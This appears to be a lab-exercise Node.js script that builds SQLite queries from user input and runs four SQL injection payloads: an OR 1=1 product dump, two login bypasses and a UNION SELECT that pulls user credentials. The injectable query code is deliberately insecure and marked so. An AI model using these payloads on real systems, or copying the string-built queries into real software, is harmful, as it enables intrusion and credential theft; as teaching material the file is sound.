// vulnerable.js - VULNERABLE to SQL injection (DO NOT USE IN PRODUCTION)
// run: node vulnerable.js

const Database = require('better-sqlite3');
const db = new Database('nyondo_stock.db');

function searchProduct(name) {
    // VULNERABLE: Using template literal directly in query
    const query = `SELECT * FROM products WHERE name LIKE '${name}'`;
    console.log(`Query: ${query}`);
    try {
        const rows = db.prepare(query).all();
        console.log(`Result:`, rows);
        console.log('');
        return rows;
    } catch (err) {
        console.log(`Result: Error - ${err.message}\n`);
    }
}

function login(username, password) {
    // VULNERABLE: Using template literal directly in query
    const query = `SELECT * FROM users WHERE username='${username}' AND password='${password}'`;
    console.log(`Query: ${query}`);
    try {
        const row = db.prepare(query).get();
        console.log(`Result:`, row);
        console.log('');
        return row;
    } catch (err) {
        console.log(`Result: Error - ${err.message}\n`);
        return null;
    }
}

console.log('========================================');
console.log('TASK 3: SQL Injection Attacks');
console.log('========================================\n');

// Attack 1 - Dump all products (bypass WHERE clause)
console.log('--- Attack 1: Dump all products using OR 1=1---');
searchProduct("' OR 1=1--");

// Attack 2 - Login bypass with no password (comment out password check)
console.log('--- Attack 2: Login as admin without password ---');
login("admin'--", "anything");

// Attack 3 - Login bypass using OR always true
console.log('--- Attack 3: Login bypass using OR always true ---');
login("' OR '1'='1", "' OR '1'='1");

// Attack 4 - UNION attack to steal user data
console.log('--- Attack 4: UNION attack to steal user credentials ---');
searchProduct("' UNION SELECT id, username, password, role FROM users--");

console.log('\nAll 4 attacks executed!');
db.close();